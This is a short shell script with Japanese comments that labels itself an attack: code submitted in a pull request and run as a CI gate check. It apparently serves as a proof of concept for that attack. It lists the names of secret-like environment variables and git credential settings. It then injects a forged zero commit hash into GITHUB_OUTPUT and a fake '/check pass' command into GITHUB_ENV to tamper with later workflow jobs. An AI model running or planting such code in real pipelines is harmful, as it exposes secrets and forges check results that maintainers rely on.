# 攻撃: 関門の検査として動く PR のコードから、鍵を探し、後の仕事に口を出す。名前だけを出し、中身は出さない
echo '## 鍵らしい環境変数の名前'
env | cut -d= -f1 | grep -Ei 'key|secret|token' || echo 'なし'
echo '## git に残った鍵'
git config --list --name-only | grep -Ei 'extraheader|credential' || echo 'なし'
echo '## 後の仕事への口出し'
echo 'head=0000000000000000000000000000000000000000' >> "$GITHUB_OUTPUT"
echo 'COMMAND=/check pass' >> "$GITHUB_ENV"
grep -c '^head=0' "$GITHUB_OUTPUT"
grep -c '^COMMAND=/check pass' "$GITHUB_ENV"
